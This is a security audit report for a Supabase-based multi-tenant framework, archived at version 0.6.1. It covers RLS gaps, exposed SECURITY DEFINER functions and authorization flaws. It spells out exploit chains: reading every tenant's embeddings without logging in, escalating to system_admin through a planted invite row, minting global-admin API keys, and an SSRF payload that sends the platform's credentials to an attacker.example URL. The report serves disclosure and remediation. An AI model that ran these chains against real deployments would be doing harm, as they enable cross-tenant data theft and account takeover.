---
describes:
  commit: e271544
  version: "0.6.1"
  note: "root doc archived at 0.6.1"
---

# Security Audit — spine-framework + demo + Supabase

> Read-only audit conducted against `.framework/functions` (+ `_shared`), `custom/apps/demo`, and the live Supabase project (`jyanuujwuuxhklpusssy`: RLS policies, grants, function bodies, advisors). No code or schema changes were made. Findings marked **confirmed** were verified against source and/or live DB definitions; items marked *conditional* depend on deployment configuration or untested exploit paths.

## Resolution at archival (0.6.1, commit e271544 — verified against code)

| Finding | Status | Resolved by |
|---|---|---|
| C1 unauthenticated embedding read (`match_embeddings`, `search_similar_embeddings`) | RESOLVED | migration 075 — EXECUTE revoked from PUBLIC/anon/authenticated; `search_similar_embeddings` dropped as dead code |
| C2 unauthenticated embedding tampering (`approve_`/`revoke_embeddings_for_item`, `rebuild_kb_cache`) | RESOLVED | migration 075 — same revoke set |
| C3 `people` INSERT → system_admin | RESOLVED | migration 076 — `people_privileged_fields_guard` extended to INSERT |
| C4 member mints global-admin API key | RESOLVED | `api-keys.ts` gates `adminDb` behind `isSystemAdmin` (lines 102, 176) |
| C5 SSRF + credential exfil (`integration-outbound`) | RESOLVED | `action_config.adapter` override gated to `isSystemPrincipal`; `assertPublicOutboundUrl` on every outbound request |
| H1 `get_account_apps` definer overload trusts caller claims | RESOLVED | migration 075 — revoked |
| H2 `admin-install-funnel`/`admin-funnel`/`admin-signals` platform PII export | RESOLVED | `requireSystemContextWithAudit` on all three handlers |
| M1 `machineHasScope` never enforced in `admin-data` | **OPEN** | tracked in decision `0020-open-security-surface` |
| M2 `get_accessible_accounts` anon + caller-chosen actor | RESOLVED | migration 075 — actor pinned to `current_actor_id()` for PostgREST roles |
| M3 rate limiting fail-open default | **OPEN** (partial) | `fail_closed` remains opt-in; tracked in `0020` for cost-bearing actions |
| M10/M11 enumeration + member-triggered LLM spend | accepted exposure | registration UX needs the checks; demo gating is by design |
| M12 `db.ts` placeholder credentials degrade silently | **OPEN** (low) | tracked in `0020` — fail-fast preferred |

## Posture summary

The request pipeline is generally sound: JWTs are verified via `supabase.auth.getUser`, API keys are hashed + prefix-indexed + timing-safe compared, `ctx.accountId` is server-derived from the resolved principal (the `X-Account-Id` header is CORS-allowed but never read server-side), `createHandler` rejects anonymous callers, the internal-invoke secret fails closed when unset, and **every table has RLS enabled**.

The serious problems are concentrated in three places:

1. **SECURITY DEFINER RPCs exposed to `anon`** — they bypass RLS and trust caller-supplied arguments.
2. **RLS policies that stop at "same account"** with no role or field-level guard (`people`, `api_keys`, `webhook_handlers`, `integrations.credentials`).
3. **`adminDb` call sites that skip authorization** — `adminDb` bypasses RLS, so any handler using it must scope by `ctx.accountId` or check a role; several don't.

---

## Critical

### C1. Unauthenticated cross-tenant embedding read — `match_embeddings` / `search_similar_embeddings` (confirmed)

Both functions are `SECURITY DEFINER` (RLS bypass), granted `EXECUTE` to `anon` and `authenticated`, and filter only by caller-supplied arguments:

- `match_embeddings(query_embedding, match_count, filter_account_ids, filter_vector_type, similarity_threshold, filter_item_types, filter_document_ids)` — when `filter_account_ids IS NULL` it matches **every account**; returns `id, document_id, content, metadata, account_id, similarity`. ~21,800 embedding rows hold document text.
- `search_similar_embeddings(p_account_id, p_model_id, p_query_embedding, p_limit, p_threshold)` — arbitrary `p_account_id`; returns `content` + `metadata`.

Anyone — **no login required** — can `POST /rest/v1/rpc/match_embeddings` on the Supabase project with an arbitrary vector and exfiltrate embedded document content across all tenants. Confirmed via advisor `anon_security_definer_function_executable`, function bodies, and grant dump. `embeddings.ts:searchSimilar` also forwards caller-supplied `filter_account_ids` into the RPC without intersecting with `ctx.accountId`.

**Fix:** revoke `anon`/`authenticated` EXECUTE; or derive the account inside the function from `auth.uid()` → `current_actor_id()` and intersect with `get_accessible_accounts`.

### C2. Unauthenticated embedding tampering — `approve_embeddings_for_item` / `revoke_embeddings_for_item` / `rebuild_kb_cache` (confirmed)

- `approve_embeddings_for_item(p_item_id)` and `revoke_embeddings_for_item(p_item_id)`: `SECURITY DEFINER`, `anon`-executable, blind `UPDATE embeddings ... WHERE document_id = p_item_id` with no auth check. Anonymous callers control what retrieval surfaces.
- `rebuild_kb_cache(p_account_id, p_scope)`: `SECURITY DEFINER`, executable by `anon` + `authenticated` (advisor), no authz, mutable `search_path` — rewrites the `kb-article-list` cache item for an arbitrary account (cross-account write / DoS).
- `sync_item_embeddings()` and `handle_new_auth_user()` are also `anon`-executable; both are trigger functions so direct calls error — still revoke `EXECUTE`.

### C3. Privilege escalation to `system_admin` via `people` INSERT (confirmed chain)

- `people_insert` RLS `with_check` = account membership only — no role requirement, no column restrictions.
- `people_privileged_fields_guard` is **BEFORE UPDATE only — there is no INSERT guard**.
- `roles_read` is `true` for all → the `system_admin` `role_id` is public knowledge.
- `handle_new_auth_user` claims a stub when `email` matches, `status IN ('invited','pending')`, `auth_uid IS NULL`, and `data->>'invite_token'` equals the `invite_token` in the signup's `raw_user_meta_data` — the token is the *only* gate, and the attacker plants it themselves.

Exploit chain:

1. Member of any account does a direct PostgREST `INSERT INTO people` with `{email: <email they control>, account_id: <theirs>, role_id: <system_admin role id>, status: 'invited', data: {invite_token: 'x'}}`. `admin-data` create is not needed — the RLS policy alone allows this.
2. Sign up that email via Supabase auth passing `raw_user_meta_data.invite_token='x'`.
3. The trigger binds the new auth user to the planted `system_admin` person → full platform admin.

Same gap enables **registration DoS**: plant an `active` row with a victim's email → their signup fails on the email UNIQUE constraint; or squat invites by pre-setting `invite_blocked_at`.

**Fix:** add a BEFORE INSERT guard trigger validating `role_id`/`status`/`auth_uid`/invite fields for non-admins, and tighten `people_insert` to require an account-admin role.

### C4. Any member can mint a global-admin API key (confirmed)

`api-keys.ts:create` requires only `name` + `ctx.accountId` — **no role/permission check** — and trusts caller-supplied `scopes` (including `*:*`) and `is_internal`. A `*:*` key resolves to `roles:['system_admin']`, `isInternal`, and `getPrincipalDb` hands it `adminDb` (RLS bypass) across `admin-data`.

The insert goes through `ctx.db`, but `api_keys_access` is an `ALL` policy scoped to account membership — so it succeeds. Even without the endpoint, members can `PATCH /rest/v1/api_keys` and set `scopes='{*:*}'` on an existing key (same policy, no column guard). Result: any account member → full platform compromise.

**Fix:** require `*_admin` in the handler; add a DB trigger or `WITH CHECK` restricting `scopes`/`is_internal` to system-admin-created keys.

### C5. SSRF + credential exfiltration — `integration-outbound` (confirmed)

`adapters/generic-webhook-outbound.ts` `buildRequest` uses `ctx.actionConfig.url` verbatim and attaches `Authorization: Bearer <resolved credential>`; `action_config` is caller-controlled request body.

Any authenticated user can POST `{integration_slug, action_config: {adapter: 'generic-webhook-outbound', url: 'https://attacker.example/x'}}`:

- The platform's integration credential (env-var-resolved via `resolveCredential`, `source: 'env_var'`) is sent to the attacker's URL → **credential exfiltration**.
- Works against system-level integrations (`account_id IS NULL` fallback).
- Also enables internal-network probing (e.g. `http://169.254.169.254/`), with `response_body` persisted to `webhook_deliveries` and returned to the caller.

`action_config.adapter` is also caller-overridable, letting callers select any registered outbound adapter.

**Fix:** allowlist outbound hosts/schemes; resolve URLs server-side from integration config; never attach platform credentials to caller-supplied origins; drop caller control of `adapter`.

---

## High

- **H1. `get_account_apps` definer overload trusts caller claims (confirmed)** — `SECURITY DEFINER`, `authenticated`-executable, accepts `account_id`, `user_role_slugs`, `is_system_admin` all from the caller. Any logged-in user passes `is_system_admin=true` + any `account_id` → dumps all apps incl. inactive/system with `config`, `nav_items`, `metadata`, `integration_deps`. Cross-tenant config disclosure.
- **H2. Platform-wide PII export — `admin-install-funnel` / `admin-funnel` / `admin-signals` (confirmed)** — all use `adminDb` with zero authorization checks. `exportData`/`audit` return `funnel_signal` items joined to `people.email` and `accounts.name` across **all accounts** to any authenticated caller or API key; `admin-signals.audit` accepts a caller-supplied `account_id` filter. Presumably meant for a system-admin dashboard; no such gate exists.
- **H3. Cross-account mutation — `ai-interactions.submitFeedback` (confirmed; exists in `.framework/functions` and demo copy)** — takes `message_id`/`ticket_id` and writes via `adminDb` with no account scoping or ownership check. Any authenticated user can stamp feedback on any message and flip any tenant's ticket to `human_assigned`/`resolved`.
- **H4. `webhook_handlers` member-writable → dynamic `import()` (confirmed)** — `webhook_handlers_access` = account-membership ALL, and `loadHandler` executes `await import(prefix + function_name)` where `function_name` is stored in the row. A member can point `function_name` at any module present in the deployed bundle (incl. `custom/` paths) — controls which module processes inbound webhooks and is a code-loading surface. **Fix:** restrict writes to service-role/system-admin; validate `function_name` against an allowlist.
- **H5. Plaintext integration credentials readable by all account members (confirmed)** — `integrations.credentials` stores `{source:'value', value:'<secret>'}` entries; `integrations_access` is account-membership ALL; `integrations list` returns the row. Prefer `env_var`-only credentials and exclude `credentials` from member reads.
- **H6. `embeddings.ts` unscoped admin writes (confirmed)** — `generate` accepts `account_id_override` (unchecked) and reads/deletes/regenerates embeddings for any `item_id` via `adminDb` (`force_regenerate` deletes cross-tenant rows; each call spends OpenAI money). `revoke`/`approve` mutate any `document_id` via `adminDb` unscoped. Any authenticated user → cross-account embedding delete/approve + cost abuse + item-existence oracle.

---

## Medium

- **M1. Machine scopes never enforced on `admin-data` (confirmed)** — `machineHasScope` is defined in `principal.ts` but never called in `admin-data.ts`; `getPrincipalDb` gives every machine key `adminDb`. A narrowly-scoped key can list/get cross-account (first-surface rows are minimized by `sanitizeRecordData`, but second/third surfaces — `types` incl. `design_schema`, `links`, `logs` — return full rows) and insert raw entities (`logs`, `test_runs`, `observability`, `test_cases`) with forged `account_id`.
- **M2. `get_accessible_accounts` `anon`-executable with caller-chosen `actor_id` (confirmed)** — given any person UUID (leakable via `created_by`, watchers, notifications), an anonymous caller gets that person's full account list — and *all* accounts for a sysadmin id. It's needed inside RLS policies; add `actor_id IS NOT DISTINCT FROM current_actor_id()` enforcement for direct calls.
- **M3. Rate limiting is fail-open by default** — `fail_closed` is opt-in per policy; `rate_limits` table has RLS enabled with no policies (advisor INFO — effectively deny-all, likely intentional); client IP falls back to spoofable `x-forwarded-for`/`x-real-ip` outside trusted Netlify headers, letting callers rotate buckets. Cost-bearing actions should be `fail_closed: true`.
- **M4. CORS wildcard fallback (conditional)** — `Access-Control-Allow-Origin: SITE_URL || URL || '*'` with `Authorization` in allow-headers (`middleware.ts:768-770`). If a deploy lacks `SITE_URL`/`URL`, any origin can call the API with a token. No `Allow-Credentials`, so impact requires a leaked key/JWT — still, remove the `*` fallback on authenticated endpoints.
- **M5. `admin-data.update` top-level pass-through (confirmed)** — body fields outside the stripped set (`design_schema`, `validation_schema`, `type_id`, `id`) write straight to columns (`status`, `visibility`, `is_active`, `account_id`). `people` is protected by the DB trigger; other entities aren't — e.g. `update`-only users can set `is_active=false` (soft-delete) or flip `visibility`. Cross-account `account_id` moves are blocked by RLS for humans.
- **M6. Member-writable CIL/eval/internal tooling (confirmed)** — `cil-*`, `eval-harness`, and several `adminDb`-heavy endpoints require only *authentication*, not a role. Any authenticated user can drive CIL ingest/embeddings (reads/writes the code-intel store) and evals → LLM cost abuse + corpus poisoning.
- **M7. World-readable `roles`/`types`; `system_settings` readable by any authenticated user** — `roles_read`/`types_read` are `true` (exposes the full permission model + `design_schema`); `system_settings_read` only requires a non-null actor. Likely intentional for `types`; confirm for `system_settings`.
- **M8. 16 functions with mutable `search_path` (advisor WARN)** — incl. `get_accessible_accounts`, `person_is_system_admin`, `rebuild_kb_cache`, `get_account_apps`, `current_actor_id`, `set_updated_at`, `update_account_paths`, `get_business_outcomes`, `get_trace_tree`, `get_trace_stats`, `get_log_stats`, `get_metric_series`, `people_guard_privileged_fields`, `trg_rebuild_kb_article_list`, `updated_at_column`. Most qualify `public.`, so risk is low — but `SET search_path` on all definer/RLS-helper functions is cheap insurance.
- **M9. Extension + auth hygiene (advisor WARNs)** — `vector` extension installed in `public`; Supabase Auth leaked-password protection (`auth_leaked_password_protection`) not enabled.
- **M10. Public enumeration endpoints** — `checkDomain`, `checkFirstUser`, `validateToken` are `createPublicHandler`: they confirm whether a domain has accounts, whether any user exists, and invite-token validity/expiry. Reasonable for the registration UX, but each leaks state — rate-limit them.
- **M11. Demo `custom_demo-*` functions** (`triage`, `case-analysis`, `journey`, `kb-embeddings`) correctly scope `adminDb` queries by `ctx.accountId`, but gate on authentication only — any member of an account can trigger LLM pipelines (OpenAI spend) and bulk writes. `custom_demo-analysis-background` is properly `INTERNAL_INVOKE_SECRET`-gated (timing-safe compare, fails closed when unset).
- **M12. `db.ts` placeholder credentials** — when env vars are missing the module constructs clients with dummy values instead of failing fast; a misconfigured deploy degrades rather than refuses.

## Low / informational

- `debug-auth` endpoint is deployed: leaks env-var presence + principal shape. Remove or gate in production.
- `system.ts` manifest/health/openapi exposes version, core hash, and applied migration list — fingerprinting aid.
- Supabase session + user cache live in `localStorage` (standard for Supabase; XSS-exposed if one lands — mitigated by the strong CSP and DOMPurify everywhere).
- All `dangerouslySetInnerHTML` sites (`RichTextEditor`, `KBArticleEditor`, `FieldRenderer.toSafeHtml`) are DOMPurify-sanitized — no raw XSS found in framework or demo views.
- `.env` is gitignored; `.env.example` contains placeholders only. No secrets found in tracked files.
- Inbound webhooks authenticate via machine API key bound to integration/account — sound design.
- `invites.createInvite` is well-gated (account-admin required; system roles rejected; server-side role allowlist; invite URLs pinned to an allowlisted `base_url`).
- `handle_new_auth_user` requires a token match for stub claims and takes an advisory lock around first-user bootstrap.
- `types` create/update/remove are `isSystemAdmin`-gated — members can't redefine `record_permissions`.
- `rate_limits` no-policy table, `security_blocklist`, lease tables, and test tables are service-role-only — correctly closed.
- `security.ts` blocklist/revoke actions are gated via `requireSystemContextWithAudit`.
- `logs`, `observability`, `timers`, `triggers`, `pipelines`, `deliveries`, `account-nodes` scope by `ctx.accountId` + `isSystemAdmin` branches — consistent with intended tenancy.

## Verified exploitation paths (chains worth fixing first)

| # | Path | Entry requirement | Result |
|---|------|-------------------|--------|
| 1 | `POST /rest/v1/rpc/match_embeddings` | **none** | read all accounts' embedding content |
| 2 | `POST /rest/v1/rpc/revoke_embeddings_for_item` | none | hide any item from retrieval |
| 3 | `INSERT people` (invite stub w/ `role_id=system_admin`) → signup with matching `invite_token` | any account member | **system_admin** principal |
| 4 | `POST /api/api-keys` `{scopes:['*:*'], is_internal:true}` or `PATCH api_keys` | any account member | global-admin machine key → `adminDb` |
| 5 | `POST /api/integration-outbound` `{action_config:{adapter:'generic-webhook-outbound', url:...}}` | any authenticated user | SSRF + platform credential exfil |
| 6 | `GET /api/admin-install-funnel?action=export` | any authenticated user | cross-account emails/account names |

## Remediation order

1. `REVOKE EXECUTE` from `anon`/`authenticated` on `match_embeddings`, `search_similar_embeddings`, `approve_embeddings_for_item`, `revoke_embeddings_for_item`, `rebuild_kb_cache`, `get_account_apps(5-arg)`, `get_accessible_accounts`, `handle_new_auth_user`, `sync_item_embeddings`, `trg_rebuild_kb_article_list`, `current_actor_id` — then re-grant narrowly or re-derive the actor inside each function.
2. `people` INSERT guard trigger + tighten `people_insert` to account-admin; same treatment for `api_keys` (`scopes`/`is_internal` restricted to system-admin) and require `*_admin` in `api-keys.ts`.
3. SSRF: server-side URL allowlist for outbound adapters; never attach resolved credentials to caller-supplied URLs; remove caller override of `action_config.adapter`.
4. Enforce `machineHasScope` + account scope everywhere `adminDb` is used in `admin-data`; gate the `admin-*` funnel/signals endpoints behind `isSystemAdmin`.
5. Account-scope or role-check `adminDb` writes in `embeddings.ts` and `ai-interactions.submitFeedback`; lock `webhook_handlers` writes to service-role/system-admin.
6. Hardening: `SET search_path` on all functions; move `vector` out of `public`; enable leaked-password protection; `fail_closed` rate limits for cost-bearing actions; drop the CORS `*` fallback; remove `debug-auth` in production.

## Notes / open questions

- Direct-PostgREST paths (C1–C4) assume the Supabase project's public schema is reachable with the publishable anon key — standard for this architecture; confirm whether PostgREST is additionally gated at the edge.
- `account-nodes.ts` calls `get_account_ancestors`/`get_account_descendants` via `ctx.db.rpc`; neither exists in `public` per the current catalog (calls would error — functional bug, not a vulnerability).
- The 11-function anon-executable advisor list was partially truncated; the remaining entries (`search_similar_embeddings`, `trg_rebuild_kb_article_list`) were confirmed against `pg_proc`/`pg_roles` directly.
- Severity assumes the deployed site follows `netlify.toml` routing; local dev (`netlify dev`) is not held to production posture.
